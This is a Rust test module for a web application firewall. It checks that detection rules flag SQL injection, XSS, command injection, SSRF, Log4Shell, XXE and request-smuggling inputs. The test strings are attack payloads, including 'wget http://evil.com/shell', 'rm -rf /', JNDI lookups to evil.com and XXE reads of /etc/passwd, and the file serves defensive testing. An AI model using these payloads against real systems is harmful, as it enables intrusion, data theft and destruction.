        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942100)
            .expect("test setup: rule 942100 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("1 UNION SELECT * FROM users"));
        assert!(rule.pattern.is_match("1 union  select password from admin"));
        assert!(!rule.pattern.is_match("trade union membership"));
    }

    #[test]
    fn test_sqli_comment_sequence() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942110)
            .expect("test setup: rule 942110 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("admin' --"));
        assert!(rule.pattern.is_match("admin' #"));
        assert!(rule.pattern.is_match("admin' /*"));
    }

    #[test]
    fn test_sqli_or_equals() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942120)
            .expect("test setup: rule 942120 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("' OR 1=1"));
        assert!(rule.pattern.is_match("' and 2=2"));
        assert!(!rule.pattern.is_match("apples or oranges"));
    }

    #[test]
    fn test_sqli_dangerous_functions() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942130)
            .expect("test setup: rule 942130 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("SLEEP(5)"));
        assert!(rule.pattern.is_match("benchmark(1000000,md5('test'))"));
        assert!(rule.pattern.is_match("LOAD_FILE('/etc/passwd')"));
    }

    #[test]
    fn test_sqli_ddl_statements() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942140)
            .expect("test setup: rule 942140 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("DROP TABLE users"));
        assert!(rule.pattern.is_match("alter table sessions"));
        assert!(rule.pattern.is_match("CREATE DATABASE pwned"));
    }

    #[test]
    fn test_sqli_stacked_queries() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942150)
            .expect("test setup: rule 942150 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("; SELECT * FROM users"));
        assert!(rule.pattern.is_match(";drop table users"));
    }

    // --- XSS detection ---

    #[test]
    fn test_xss_script_tag() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 941100)
            .expect("test setup: rule 941100 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("<script>alert(1)</script>"));
        assert!(rule.pattern.is_match("<SCRIPT src=evil.js>"));
        assert!(!rule.pattern.is_match("noscript"));
    }

    #[test]
    fn test_xss_event_handler() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 941110)
            .expect("test setup: rule 941110 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("onerror=alert(1)"));
        assert!(rule.pattern.is_match("onload=fetch('http://evil')"));
        assert!(rule.pattern.is_match("ONCLICK=steal()"));
    }

    #[test]
    fn test_xss_javascript_uri() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 941120)
            .expect("test setup: rule 941120 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("javascript:alert(1)"));
        assert!(rule.pattern.is_match("JAVASCRIPT : void(0)"));
    }

    #[test]
    fn test_xss_iframe() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 941140)
            .expect("test setup: rule 941140 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("<iframe src=evil.com>"));
        assert!(rule.pattern.is_match("<OBJECT data=x>"));
        assert!(rule.pattern.is_match("<embed src=x>"));
    }

    // --- Path Traversal detection ---

    #[test]
    fn test_path_traversal_dot_dot() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 930100)
            .expect("test setup: rule 930100 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("../../../etc/passwd"));
        assert!(rule.pattern.is_match("..\\windows\\system32"));
        assert!(rule.pattern.is_match("%2e%2e/"));
        assert!(rule.pattern.is_match("%2e%2e%2f"));
    }

    #[test]
    fn test_path_traversal_sensitive_files() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 930110)
            .expect("test setup: rule 930110 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("/etc/passwd"));
        assert!(rule.pattern.is_match("/etc/shadow"));
        assert!(rule.pattern.is_match("/proc/self"));
        assert!(rule.pattern.is_match("/.env"));
        assert!(rule.pattern.is_match("/.git/config"));
    }

    #[test]
    fn test_path_traversal_null_byte() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 930120)
            .expect("test setup: rule 930120 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("file.php%00.jpg"));
    }

    // --- Command Injection detection ---

    #[test]
    fn test_cmdi_shell_operators() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 932100)
            .expect("test setup: rule 932100 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("; cat /etc/passwd"));
        assert!(rule.pattern.is_match("| whoami"));
        assert!(rule.pattern.is_match("& wget http://evil.com/shell"));
    }

    #[test]
    fn test_cmdi_backtick() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 932110)
            .expect("test setup: rule 932110 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("`id`"));
        assert!(rule.pattern.is_match("$(cat /etc/passwd)"));
    }

    // --- CRLF Injection ---

    #[test]
    fn test_crlf_injection() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 920110)
            .expect("test setup: rule 920110 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("header%0d%0ainjected: value"));
        assert!(rule.pattern.is_match("value%0d%0aSet-Cookie: evil"));
        assert!(!rule.pattern.is_match("normal header value"));
    }

    // --- SSRF detection ---

    #[test]
    fn test_ssrf_cloud_metadata() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 934100)
            .expect("test setup: rule 934100 must exist in CRS ruleset");
        assert!(rule
            .pattern
            .is_match("http://169.254.169.254/latest/meta-data/"));
        assert!(rule
            .pattern
            .is_match("http://metadata.google.internal/computeMetadata/"));
        assert!(!rule.pattern.is_match("http://example.com/page"));
    }

    #[test]
    fn test_ssrf_localhost() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 934110)
            .expect("test setup: rule 934110 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("http://localhost/admin"));
        assert!(rule.pattern.is_match("http://127.0.0.1:8080/"));
        assert!(rule.pattern.is_match("http://[::1]/secret"));
        assert!(rule.pattern.is_match("http://0.0.0.0/"));
        assert!(!rule.pattern.is_match("http://example.com/"));
    }

    #[test]
    fn test_ssrf_dangerous_scheme() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 934120)
            .expect("test setup: rule 934120 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("file:///etc/passwd"));
        assert!(rule.pattern.is_match("gopher://evil.com/_GET"));
        assert!(rule.pattern.is_match("dict://evil.com/info"));
        assert!(rule.pattern.is_match("ldap://evil.com/dc=com"));
        assert!(!rule.pattern.is_match("https://example.com/"));
    }

    #[test]
    fn test_ssrf_internal_network() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 934130)
            .expect("test setup: rule 934130 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("http://10.0.0.1:8080/admin"));
        assert!(rule.pattern.is_match("http://172.16.0.1/"));
        assert!(rule.pattern.is_match("http://192.168.1.1/"));
        assert!(!rule.pattern.is_match("http://8.8.8.8/"));
    }

    // --- Log4Shell / JNDI detection ---

    #[test]
    fn test_log4shell_jndi() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 944100)
            .expect("test setup: rule 944100 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("${jndi:ldap://evil.com/a}"));
        assert!(rule.pattern.is_match("${${lower:j}ndi:ldap://evil.com}"));
        assert!(rule.pattern.is_match("${jndi:rmi://evil.com/obj}"));
        assert!(!rule.pattern.is_match("${variable}"));
    }

    #[test]
    fn test_log4shell_jndi_protocol() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 944110)
            .expect("test setup: rule 944110 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("jndi:ldap://evil.com"));
        assert!(rule.pattern.is_match("jndi:rmi://evil.com"));
        assert!(rule.pattern.is_match("jndi:dns://evil.com"));
        assert!(!rule.pattern.is_match("jndi_config=true"));
    }

    // --- XXE detection ---

    #[test]
    fn test_xxe_doctype() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 936100)
            .expect("test setup: rule 936100 must exist in CRS ruleset");
        assert!(rule
            .pattern
            .is_match("<!DOCTYPE foo SYSTEM \"http://evil.com/xxe.dtd\">"));
        assert!(rule
            .pattern
            .is_match("<!DOCTYPE foo PUBLIC \"-//W3C\" \"http://evil.com\">"));
        assert!(!rule.pattern.is_match("<html>normal page</html>"));
    }

    #[test]
    fn test_xxe_entity() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 936110)
            .expect("test setup: rule 936110 must exist in CRS ruleset");
        assert!(rule
            .pattern
            .is_match("<!ENTITY xxe SYSTEM \"file:///etc/passwd\">"));
        assert!(rule
            .pattern
            .is_match("<!ENTITY xxe SYSTEM 'http://evil.com/data'>"));
        assert!(!rule.pattern.is_match("<entity>normal xml</entity>"));
    }

    // --- Category as_str ---

    #[test]
    fn test_category_as_str() {
        assert_eq!(RuleCategory::SqlInjection.as_str(), "sql_injection");
        assert_eq!(RuleCategory::Xss.as_str(), "xss");
        assert_eq!(RuleCategory::PathTraversal.as_str(), "path_traversal");
        assert_eq!(RuleCategory::CommandInjection.as_str(), "command_injection");
        assert_eq!(
            RuleCategory::ProtocolViolation.as_str(),
            "protocol_violation"
        );
        assert_eq!(RuleCategory::SSRF.as_str(), "SSRF");
        assert_eq!(RuleCategory::LogInjection.as_str(), "log_injection");
        assert_eq!(RuleCategory::XXE.as_str(), "XXE");
    }

    // --- New rules (v1.0.1) ---

    #[test]
    fn test_sqli_auth_bypass() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942170)
            .expect("test setup: rule 942170 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("' OR '1'='1"));
        assert!(rule.pattern.is_match("' or true--"));
        assert!(rule.pattern.is_match("%27 OR 1=1"));
        assert!(!rule.pattern.is_match("username=admin"));
    }

    #[test]
    fn test_sqli_info_schema() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942180)
            .expect("test setup: rule 942180 must exist in CRS ruleset");
        assert!(rule
            .pattern
            .is_match("SELECT * FROM information_schema.tables"));
        assert!(rule.pattern.is_match("sqlite_master"));
        assert!(rule.pattern.is_match("pg_catalog"));
        assert!(!rule.pattern.is_match("SELECT name FROM users"));
    }

    #[test]
    fn test_sqli_encoding_evasion() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942190)
            .expect("test setup: rule 942190 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("CHAR(0x61,0x64)"));
        assert!(rule.pattern.is_match("concat(0x7e,version())"));
        assert!(!rule.pattern.is_match("character set utf8"));
    }

    #[test]
    fn test_nosql_injection() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 942200)
            .expect("test setup: rule 942200 must exist in CRS ruleset");
        assert!(rule.pattern.is_match(r#"{"$gt":""}"#));
        assert!(rule.pattern.is_match("$where"));
        assert!(rule.pattern.is_match("$ne"));
        assert!(!rule.pattern.is_match("total: $100"));
    }

    #[test]
    fn test_xss_eval() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 941160)
            .expect("test setup: rule 941160 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("eval('alert(1)')"));
        assert!(rule.pattern.is_match("setTimeout(payload)"));
        assert!(rule.pattern.is_match("constructor('return this')"));
        assert!(!rule.pattern.is_match("evaluate the results"));
    }

    #[test]
    fn test_xss_base64() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 941170)
            .expect("test setup: rule 941170 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("atob('YWxlcnQ=')"));
        assert!(rule.pattern.is_match("data:text/html;base64,PHNjcmlwdD4="));
        assert!(!rule.pattern.is_match("database connection"));
    }

    #[test]
    fn test_backup_file_access() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 930130)
            .expect("test setup: rule 930130 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("/config.bak"));
        assert!(rule.pattern.is_match("/dump.sql"));
        assert!(rule.pattern.is_match("/dump.sql.gz"));
        assert!(!rule.pattern.is_match("/style.css"));
        assert!(!rule.pattern.is_match("/release-1.2.tar.gz"));
    }

    #[test]
    fn test_powershell_injection() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 932130)
            .expect("test setup: rule 932130 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("powershell -enc"));
        assert!(rule.pattern.is_match("certutil -urlcache"));
        assert!(!rule.pattern.is_match("power supply"));
    }

    #[test]
    fn test_request_smuggling() {
        // v1.5.1 audit H-3 : rule 920140 moved to `header_scoped`
        // and now matches the header VALUE only (the previous
        // pattern looked for `transfer-encoding:` inside the value
        // and was inert against tuple-split headers). The
        // smuggling shape is `chunked` listed twice in the same
        // Transfer-Encoding value.
        let rs = RuleSet::default_crs();
        let rule = rs
            .header_scoped()
            .iter()
            .find(|r| r.id == 920140)
            .expect("test setup: rule 920140 must exist in CRS header-scoped ruleset");
        assert_eq!(rule.target_headers, &["transfer-encoding"]);
        // Smuggling shapes (value only)
        assert!(rule.pattern.is_match("chunked, chunked"));
        assert!(rule.pattern.is_match("chunked,chunked"));
        assert!(rule.pattern.is_match("CHUNKED, chunked")); // case-insensitive
                                                            // Legitimate shapes must NOT match
        assert!(!rule.pattern.is_match("chunked"));
        assert!(!rule.pattern.is_match("gzip, chunked"));
        assert!(!rule.pattern.is_match("identity"));
    }

    #[test]
    fn test_invalid_content_length_header_scoped() {
        // v1.5.1 audit H-3 : rule 920100 moved to header_scoped
        // and now matches the value of `Content-Length` only.
        // A valid CL is decimal digits + optional surrounding
        // whitespace ; anything else is a smuggling indicator.
        let rs = RuleSet::default_crs();
        let rule = rs
            .header_scoped()
            .iter()
            .find(|r| r.id == 920100)
            .expect("test setup: rule 920100 must exist in CRS header-scoped ruleset");
        assert_eq!(rule.target_headers, &["content-length"]);
        // Smuggling shapes
        assert!(rule.pattern.is_match("abc"));
        assert!(rule.pattern.is_match("100, 200"));
        assert!(rule.pattern.is_match("-1"));
        assert!(rule.pattern.is_match("0x10"));
        assert!(rule.pattern.is_match("")); // empty value is also invalid
                                            // Legitimate shapes
        assert!(!rule.pattern.is_match("0"));
        assert!(!rule.pattern.is_match("1024"));
        assert!(!rule.pattern.is_match("  42  ")); // surrounding whitespace OK
    }

    #[test]
    fn test_proxy_header_injection_header_scoped() {
        // v1.5.1 audit H-3 : rule 920120 moved to header_scoped
        // and now matches shell metacharacters in the value of
        // any of the trusted-proxy headers.
        let rs = RuleSet::default_crs();
        let rule = rs
            .header_scoped()
            .iter()
            .find(|r| r.id == 920120)
            .expect("test setup: rule 920120 must exist in CRS header-scoped ruleset");
        assert_eq!(
            rule.target_headers,
            &["x-forwarded-host", "x-original-url", "x-rewrite-url"]
        );
        // Shell-meta / HTML injection
        assert!(rule.pattern.is_match("evil.com|whoami"));
        assert!(rule.pattern.is_match("evil.com; rm -rf /"));
        assert!(rule.pattern.is_match("a&b"));
        assert!(rule.pattern.is_match("<script>"));
        // Legitimate
        assert!(!rule.pattern.is_match("api.example.com"));
        assert!(!rule.pattern.is_match("/admin/users/123"));
    }

    #[test]
    fn test_scanner_detection() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 913100)
            .expect("test setup: rule 913100 must exist in CRS ruleset");
        assert!(rule.pattern.is_match("sqlmap/1.0"));
        assert!(rule.pattern.is_match("Nikto/2.1.6"));
        assert!(rule
            .pattern
            .is_match("Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"));
        assert!(!rule.pattern.is_match("python-httpx/0.27.0"));
        assert!(!rule.pattern.is_match("Mozilla/5.0"));
    }

    #[test]
    fn test_deserialization() {
        let rs = RuleSet::default_crs();
        let rule = rs
            .rules()
            .iter()
            .find(|r| r.id == 944130)
            .expect("test setup: rule 944130 must exist in CRS ruleset");
        assert!(rule.pattern.is_match(r#"O:4:"User":1:{}"#));
        assert!(rule.pattern.is_match("rO0ABX"));
        assert!(rule.pattern.is_match("php://filter/convert.base64-encode"));
        assert!(!rule.pattern.is_match("photos of cats"));
    }

    /// The disable list and the event attribution key on the id alone.
    #[test]
    fn every_rule_has_an_id_of_its_own() {
        let rs = RuleSet::default_crs();
        let general = rs.rules().iter().map(|r| r.id);
        let ids: std::collections::HashSet<u32> = general
            .chain(rs.header_scoped().iter().map(|r| r.id))
            .collect();
        assert_eq!(ids.len(), rs.len());
    }
}
